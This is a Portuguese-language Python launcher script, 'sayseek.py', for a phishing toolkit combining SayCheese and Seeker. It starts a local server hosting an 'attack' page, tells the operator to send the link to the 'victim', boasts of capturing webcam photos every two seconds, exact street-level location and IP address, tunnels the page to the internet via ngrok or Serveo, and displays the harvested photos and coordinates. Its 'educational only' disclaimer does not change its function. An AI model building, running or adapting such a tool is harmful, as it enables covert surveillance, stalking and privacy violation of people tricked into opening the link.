#!/usr/bin/env python3
# sayseek.py - Painel completo SayCheese + Seeker para Windows
# APENAS PARA ESTUDOS EM AMBIENTE CONTROLADO

import os
import sys
import subprocess
import time
import webbrowser
import json
import socket
from datetime import datetime

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_banner():
    banner = f"""
{'\033[92m'}
   _____           _____          _     
  / ____|         / ____|        | |    
 | (___    __ _  | (___   1961   | | __ 
  \___ \  / _` |  \___ \   __/   | |/ / 
  ____) || (_| |  ____) |        |   <  
 |_____/  \__, | |_____/         |_|\_\ 
           __/ |                         
          |___/                          
{'\033[0m'}
    [~] SaySeek - Webcam + IP/Location com ENDEREÇO EXATO [~]
    [~] Apenas para fins educacionais ~ Não me responsabilizo pelo uso indevido

{'\033[93m'}╔════════════════════════════════════════════════════════════════╗{'\033[0m'}
{'\033[93m'}║                        OPÇÕES DISPONÍVEIS                        ║{'\033[0m'}
{'\033[93m'}╠════════════════════════════════════════════════════════════════╣{'\033[0m'}
{'\033[93m'}║                                                                    ║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [1]{'\033[0m'} ▶  Iniciar Ataque COMPLETO (Webcam + Localização + Endereço){'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [2]{'\033[0m'} 📊 Ver Dados Capturados (Fotos + Localizações)          {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [3]{'\033[0m'} 🌐 Abrir Painel Admin no Navegador (Visual Completo)     {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [4]{'\033[0m'} 🚀 Iniciar Ngrok (Expor para Internet - Porta 5000)     {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [5]{'\033[0m'} 🔗 Iniciar Serveo (Alternativa Grátis - Sem Cadastro)   {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [6]{'\033[0m'} 📸 Testar Câmera (Verificar se sua câmera funciona)     {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [7]{'\033[0m'} 🧹 Limpar Todos os Dados Capturados                       {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║  {'\033[96m'} [8]{'\033[0m'} ❌ Sair                                                     {'\033[93m'}║{'\033[0m'}
{'\033[93m'}║                                                                    ║{'\033[0m'}
{'\033[93m'}╚════════════════════════════════════════════════════════════════╝{'\033[0m'}
    """
    print(banner)

def verificar_arquivos():
    """Verifica se os arquivos necessários existem"""
    arquivos_necessarios = ["server_completo.py", "templates/attack.html"]
    faltando = []
    
    for arquivo in arquivos_necessarios:
        if not os.path.exists(arquivo):
            faltando.append(arquivo)
    
    if faltando:
        print("\n[!] Arquivos faltando:")
        for f in faltando:
            print(f"    - {f}")
        print("\n[!] Certifique-se de que todos os arquivos estão na pasta correta!")
        print("\n[!] Estrutura esperada:")
        print("    SaySeek/")
        print("    ├── sayseek.py")
        print("    ├── server_completo.py")
        print("    └── templates/")
        print("        └── attack.html")
        return False
    return True

def verificar_porta(porta):
    """Verifica se a porta está em uso"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    resultado = sock.connect_ex(('127.0.0.1', porta))
    sock.close()
    return resultado == 0

def start_attack():
    """Inicia o servidor completo (SayCheese + Seeker juntos)"""
    print("\n[+] Verificando arquivos...")
    
    if not verificar_arquivos():
        input("\nPressione Enter para voltar...")
        return
    
    # Verifica se já tem servidor rodando na porta 5000
    if verificar_porta(5000):
        print("\n[!] Já existe um servidor rodando na porta 5000!")
        resposta = input("[?] Deseja encerrar o servidor atual? (s/n): ")
        if resposta.lower() == 's':
            print("[+] Tentando encerrar servidor...")
            os.system('netstat -ano | findstr :5000 | findstr LISTENING')
            print("\n[!] Manualmente: identifique o PID e execute: taskkill /PID <numero> /F")
            input("\nPressione Enter após encerrar o servidor...")
        else:
            input("\nPressione Enter para voltar...")
            return
    
    print("[+] Iniciando servidor SaySeek COMPLETO na porta 5000...")
    
    # Inicia o servidor em uma nova janela
    try:
        processo = subprocess.Popen(
            ["start", "cmd", "/k", "python server_completo.py"], 
            shell=True
        )
        time.sleep(4)
    except Exception as e:
        print(f"[!] Erro ao iniciar servidor: {e}")
        input("\nPressione Enter para voltar...")
        return
    
    # Verifica se o servidor realmente iniciou
    if verificar_porta(5000):
        print("\n" + "="*65)
        print(f"{'\033[92m'}[✅] SERVIDOR COMPLETO RODANDO COM SUCESSO!{'\033[0m'}")
        print("="*65)
        print(f"{'\033[96m'}[+] Página de Ataque (ENVIAR PARA VÍTIMA):{'\033[0m'} http://localhost:5000")
        print(f"{'\033[96m'}[+] Painel Admin (VOCÊ VÊ OS DADOS):{'\033[0m'}     http://localhost:5000/admin")
        print("="*65)
        
        print(f"\n{'\033[93m'}[⚡] O QUE A VÍTIMA VAI PERDER:{'\033[0m'}")
        print(f"    {'\033[92m'}📸 WEBCAM{'\033[0m'} - Foto a cada 2 segundos")
        print(f"    {'\033[92m'}📍 LOCALIZAÇÃO EXATA{'\033[0m'} - Rua, Cidade, Estado, País")
        print(f"    {'\033[92m'}🌐 IP ADDRESS{'\033[0m'} - Endereço IP da vítima")
        print(f"    {'\033[92m'}🗺️ GOOGLE MAPS{'\033[0m'} - Link direto com zoom máximo")
        
        print(f"\n{'\033[93m'}[!] Para expor publicamente (Ngrok/Serveo), use opção 4 ou 5{'\033[0m'}")
        
        print(f"\n{'\033[91m'}[!] Para PARAR o servidor, feche a janela do CMD que abriu{'\033[0m'}")
        
        # Abre o navegador automaticamente
        webbrowser.open("http://localhost:5000")
        
        input("\n\n[?] Pressione Enter para voltar ao menu (servidor continua rodando)...")
    else:
        print(f"\n{'\033[91m'}[❌] ERRO: Servidor não conseguiu iniciar!{'\033[0m'}")
        print("[!] Verifique se o Python está instalado corretamente")
        print("[!] Tente executar manualmente: python server_completo.py")
        input("\nPressione Enter para voltar...")

def view_captured_data():
    """Mostra os dados capturados no terminal com endereço EXATO"""
    clear_screen()
    print("\n" + "="*70)
    print(f"{'\033[93m'}[+] DADOS CAPTURADOS - SaySeek{'\033[0m'}")
    print("="*70)
    
    # Mostra fotos do SayCheese
    print(f"\n{'\033[92m'}📸 SAYCHEESE - Fotos capturadas:{'\033[0m'}")
    photos_dir = "data/photos"
    if os.path.exists(photos_dir):
        photos = [p for p in os.listdir(photos_dir) if p.endswith('.png')]
        if photos:
            print(f"    Total: {len(photos)} fotos\n")
            for i, photo in enumerate(reversed(photos[-10:]), 1):
                filepath = os.path.join(photos_dir, photo)
                size = os.path.getsize(filepath)
                modified = datetime.fromtimestamp(os.path.getmtime(filepath))
                print(f"    {i}. {photo}")
                print(f"       Tamanho: {size} bytes | Horário: {modified.strftime('%H:%M:%S')}")
            
            if len(photos) > 10:
                print(f"\n    ... e mais {len(photos) - 10} fotos (veja no painel admin)")
            
            open_folder = input("\n[?] Deseja abrir a pasta das fotos? (s/n): ")
            if open_folder.lower() == 's':
                os.startfile(photos_dir)
        else:
            print("    └── Nenhuma foto capturada ainda.")
    else:
        print("    └── Nenhuma foto capturada ainda.")
    
    # Mostra dados do Seeker com ENDEREÇO EXATO
    print(f"\n{'\033[92m'}📍 SEEKER - Localizações capturadas:{'\033[0m'}")
    data_file = "data/locations.json"
    if os.path.exists(data_file):
        try:
            with open(data_file, 'r', encoding='utf-8') as f:
                data = json.load(f)
            
            if data:
                print(f"\n    Total de capturas: {len(data)}\n")
                for i, entry in enumerate(reversed(data), 1):
                    print(f"    {'═'*55}")
                    print(f"    {'\033[96m'}📍 Captura #{i}{'\033[0m'}")
                    print(f"    {'─'*55}")
                    print(f"    🌐 IP: {entry.get('ip_address', 'N/A')}")
                    print(f"    📌 Coordenadas: {entry.get('lat', 'N/A')}, {entry.get('lon', 'N/A')}")
                    print(f"    🎯 Precisão: {entry.get('accuracy', 'N/A')} metros")
                    print(f"    🕐 Horário: {entry.get('timestamp', 'N/A')}")
                    
                    if entry.get('lat') and entry.get('lon'):
                        print(f"    {'─'*55}")
                        print(f"    {'\033[94m'}🗺️ Google Maps:{'\033[0m'}")
                        print(f"    https://www.google.com/maps?q={entry['lat']},{entry['lon']}")
                    print()
                    
                    if i >= 5:
                        if len(data) > 5:
                            print(f"    ... e mais {len(data) - 5} capturas (veja no painel admin)")
                        break
            else:
                print("    └── Nenhuma localização capturada ainda.")
        except Exception as e:
            print(f"    └── Erro ao ler dados: {e}")
    else:
        print("    └── Nenhuma localização capturada ainda.")
    
    print("\n" + "="*70)
    input("\nPressione Enter para voltar ao menu...")

def open_admin():
    """Abre o painel admin no navegador com todas as funcionalidades"""
    if not verificar_porta(5000):
        print("\n[!] Servidor NÃO está rodando!")
        print("[!] Primeiro inicie o ataque (opção 1)")
        input("\nPressione Enter para voltar...")
        return
    
    webbrowser.open("http://localhost:5000/admin")
    print("\n[+] ✅ Abrindo painel admin no navegador...")
    input("\nPressione Enter para continuar...")

def start_ngrok():
    """Inicia Ngrok para expor o servidor"""
    if not verificar_porta(5000):
        print("\n[!] Servidor NÃO está rodando!")
        print("[!] Primeiro inicie o ataque (opção 1)")
        input("\nPressione Enter para voltar...")
        return
    
    if not os.path.exists("ngrok.exe"):
        print("\n[!] Ngrok.exe não encontrado!")
        print("[!] Baixe em: https://ngrok.com/download")
        print("[!] Coloque o ngrok.exe na mesma pasta do projeto")
        input("\nPressione Enter para voltar...")
        return
    
    print("\n[+] Iniciando Ngrok na porta 5000...")
    subprocess.Popen(["start", "cmd", "/k", "ngrok http 5000"], shell=True)
    time.sleep(4)
    
    print("\n[+] ✅ Ngrok iniciado!")
    print("[+] Acesse http://localhost:4040 para ver a URL gerada")
    print("\n[!] Envie o link https://XXXX.ngrok-free.app para a vítima")
    
    webbrowser.open("http://localhost:4040")
    input("\nPressione Enter para voltar ao menu...")

def start_serveo():
    """Inicia Serveo para expor o servidor"""
    if not verificar_porta(5000):
        print("\n[!] Servidor NÃO está rodando!")
        print("[!] Primeiro inicie o ataque (opção 1)")
        input("\nPressione Enter para voltar...")
        return
    
    print("\n[+] Iniciando túnel Serveo na porta 5000...")
    print("[!] Requer SSH instalado no Windows")
    
    confirm = input("\n[?] Continuar? (s/n): ")
    if confirm.lower() == 's':
        subprocess.Popen(["start", "cmd", "/k", "ssh -R 80:localhost:5000 serveo.net"], shell=True)
        print("\n[+] ✅ Serveo iniciado!")
    
    input("\nPressione Enter para voltar ao menu...")

def testar_camera():
    """Testa se a câmera do seu PC funciona usando o template"""
    print("\n[+] Testando câmera...")
    
    # Verifica se o servidor está rodando
    if verificar_porta(5000):
        webbrowser.open("http://localhost:5000")
        print("[+] ✅ Abrindo página de ataque no navegador!")
        print("[+] Se você vir sua imagem, a câmera está funcionando!")
    else:
        print("[!] Servidor não está rodando!")
        print("[!] Primeiro inicie o ataque (opção 1)")
    
    input("\nPressione Enter para voltar ao menu...")

def clear_all_data():
    """Limpa todos os dados capturados"""
    print("\n" + "="*50)
    print(f"{'\033[91m'}[!] ATENÇÃO: Isso vai apagar TODOS os dados capturados!{'\033[0m'}")
    print("="*50)
    
    photos_count = 0
    locations_count = 0
    
    photos_dir = "data/photos"
    if os.path.exists(photos_dir):
        photos_count = len([p for p in os.listdir(photos_dir) if p.endswith('.png')])
    
    data_file = "data/locations.json"
    if os.path.exists(data_file):
        try:
            with open(data_file, 'r') as f:
                data = json.load(f)
                locations_count = len(data)
        except:
            pass
    
    print(f"\n[!] Serão apagados:")
    print(f"    📸 Fotos: {photos_count}")
    print(f"    📍 Localizações: {locations_count}")
    
    confirm = input("\n[?] Tem certeza? (s/N): ")
    if confirm.lower() != 's':
        print("[+] Operação cancelada.")
        input("\nPressione Enter para voltar...")
        return
    
    # Limpa fotos
    if os.path.exists(photos_dir):
        for file in os.listdir(photos_dir):
            file_path = os.path.join(photos_dir, file)
            try:
                if os.path.isfile(file_path):
                    os.unlink(file_path)
            except Exception as e:
                print(f"[!] Erro ao deletar {file_path}: {e}")
    
    # Limpa dados JSON
    if os.path.exists(data_file):
        with open(data_file, 'w') as f:
            json.dump([], f)
    
    log_file = "data/activity_log.json"
    if os.path.exists(log_file):
        with open(log_file, 'w') as f:
            json.dump([], f)
    
    print("\n[+] ✅ Todos os dados foram LIMPOS!")
    input("\nPressione Enter para voltar ao menu...")

def main():
    while True:
        clear_screen()
        show_banner()
        choice = input("\n[?] Escolha uma opção: ")
        
        if choice == "1":
            start_attack()
        elif choice == "2":
            view_captured_data()
        elif choice == "3":
            open_admin()
        elif choice == "4":
            start_ngrok()
        elif choice == "5":
            start_serveo()
        elif choice == "6":
            testar_camera()
        elif choice == "7":
            clear_all_data()
        elif choice == "8":
            print("\n[+] Saindo...")
            sys.exit(0)
        else:
            print("\n[!] Opção inválida!")
            time.sleep(1)

if __name__ == "__main__":
    main()